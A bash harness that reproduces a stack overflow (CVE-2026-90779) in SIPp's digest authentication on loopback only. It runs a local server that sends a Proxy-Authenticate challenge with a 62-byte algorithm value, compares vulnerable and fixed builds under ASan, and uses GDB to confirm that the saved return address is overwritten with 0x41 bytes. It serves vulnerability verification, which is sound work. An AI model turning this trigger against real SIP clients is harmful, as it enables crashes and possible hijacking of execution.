#!/usr/bin/env bash
# Loopback 407 wire path for CVE-2026-90779: a real SIPp UAC answers a real
# Proxy-Authenticate 407 challenge whose algorithm= value is 62 chosen bytes.
# Separate from run-wire.sh so the outstanding 401 witness replay stays stable.
# Everything binds to 127.0.0.1 only; every UAS is killed on exit.
set -uo pipefail
ROOT=$(cd -- "$(dirname -- "${BASH_SOURCE[0]}")/.." && pwd)
cd "$ROOT"
OUT=${1:-"$ROOT/wire/replay407"}
mkdir -p "$OUT"

run_uas() {
    local bin=$1 scene=$2 port=$3 tag=$4 trace=${5:-}
    local args=(-sf "wire/$scene" -i 127.0.0.1 -p "$port" -nostdin -m 1 -l 1 -timeout 25s)
    if [[ -n $trace ]]; then args+=(-trace_msg -message_file "$OUT/$trace"); fi
    ASAN_OPTIONS=detect_leaks=0 "$bin" "${args[@]}" > "$OUT/$tag.log" 2>&1 &
    UAS_PID=$!
}

run_uac() {
    local bin=$1 port=$2 tag=$3 trace=${4:-}
    local args=(-sf wire/uac-auth-407.xml 127.0.0.1:"$port" -i 127.0.0.1 -p "$((port + 1))"
        -nostdin -au sippuser -ap sippassword -m 1 -l 1 -timeout 15s)
    if [[ -n $trace ]]; then args+=(-trace_msg -message_file "$OUT/$trace"); fi
    ASAN_OPTIONS=detect_leaks=0 timeout 30s "$bin" "${args[@]}" > "$OUT/$tag.log" 2>&1
    printf '%d' "$?" > "$OUT/$tag.rc"
}

cleanup() {
    if [[ -n ${UAS_PID:-} ]]; then
        kill "$UAS_PID" 2>/dev/null || true
        wait "$UAS_PID" 2>/dev/null || true
    fi
}
trap cleanup EXIT
UAS_PID=

# Arm 1: vulnerable ASan UAC, 407 with 62-byte algorithm= in Proxy-Authenticate.
run_uas ./out-vuln/sipp uas-407-attack.xml 15101 w407-1-uas w407-1-uas-messages.log
sleep 2
run_uac ./out-vuln/sipp 15101 w407-1-uac-vuln-attack w407-1-uac-messages.log
cleanup; UAS_PID=

# Arm 2: fixed v3.7.8 ASan UAC, same 407 challenge.
run_uas ./out-fixed/sipp uas-407-attack.xml 15111 w407-2-uas
sleep 2
run_uac ./out-fixed/sipp 15111 w407-2-uac-fixed-attack
cleanup; UAS_PID=

# Arm 3: vulnerable plain UAC under read-only GDB; inspect the saved return
# target at auth.cpp:190 and its mappings, then continue to observe the fault.
run_uas ./out-vuln/sipp uas-407-attack.xml 15121 w407-3-uas
sleep 2
gdb -q -batch -ex 'set pagination off' \
    -ex "break $ROOT/build-vuln/sipp-3.7.7/src/auth.cpp:190" \
    -ex run -ex 'printf "\n=== FRAME ===\n"' -ex 'bt 4' \
    -ex 'printf "\n=== STACK AT RSP ===\n"' -ex 'x/12gx $rsp' \
    -ex 'printf "\n=== RIP TARGET MAPPING ===\n"' -ex 'info proc mappings' \
    -ex 'printf "\n=== CONTINUE ===\n"' -ex continue -ex 'bt 3' \
    -ex 'info registers rip' \
    --args ./out-vuln-plain/sipp -sf wire/uac-auth-407.xml 127.0.0.1:15121 \
    -i 127.0.0.1 -p 15122 -nostdin -au sippuser -ap sippassword \
    -m 1 -l 1 -timeout 15s -trace_msg \
    -message_file "$OUT/w407-3-uac-messages.log" > "$OUT/w407-3-uac-gdb.log" 2>&1
printf '%d' "$?" > "$OUT/w407-3-uac-gdb.rc"
cleanup; UAS_PID=

pass=0; fail=0
check() {
    if eval "$2"; then printf 'PASS %s\n' "$1"; pass=$((pass + 1))
    else printf 'FAIL %s\n' "$1"; fail=$((fail + 1)); fi
}
f() { cat "$OUT/$1" 2>/dev/null; }
check 'w407-wire-proxy-auth-header' \
    "f w407-1-uac-messages.log | grep -q 'Proxy-Authenticate: Digest' && f w407-1-uac-messages.log | grep -Eq 'algorithm=A{62}([^A]|$)'"
check 'w407-vuln-asan-write62' \
    "f w407-1-uac-vuln-attack.log | grep -q 'WRITE of size 62' && f w407-1-uac-vuln-attack.log | grep -q 'auth.cpp:189' && f w407-1-uac-vuln-attack.log | grep -q 'call.cpp:4058'"
check 'w407-fixed-no-asan' \
    "! f w407-2-uac-fixed-attack.log | grep -q AddressSanitizer && f w407-2-uac-fixed-attack.log | grep -q 'must use MD5'"
check 'w407-wire-saved-rip-and-sigsegv' \
    "f w407-3-uac-gdb.log | grep -q 'auth.cpp:190' && f w407-3-uac-gdb.log | grep -q '0x4141414141414141' && f w407-3-uac-gdb.log | grep -q 'SIGSEGV, Segmentation fault'"
check 'w407-target-not-mapped' \
    "! f w407-3-uac-gdb.log | grep -A200 'RIP TARGET MAPPING' | grep -q '0x4141414141414141'"
printf 'TOTAL: %d PASS / %d FAIL\n' "$pass" "$fail"
[[ $fail -eq 0 ]]
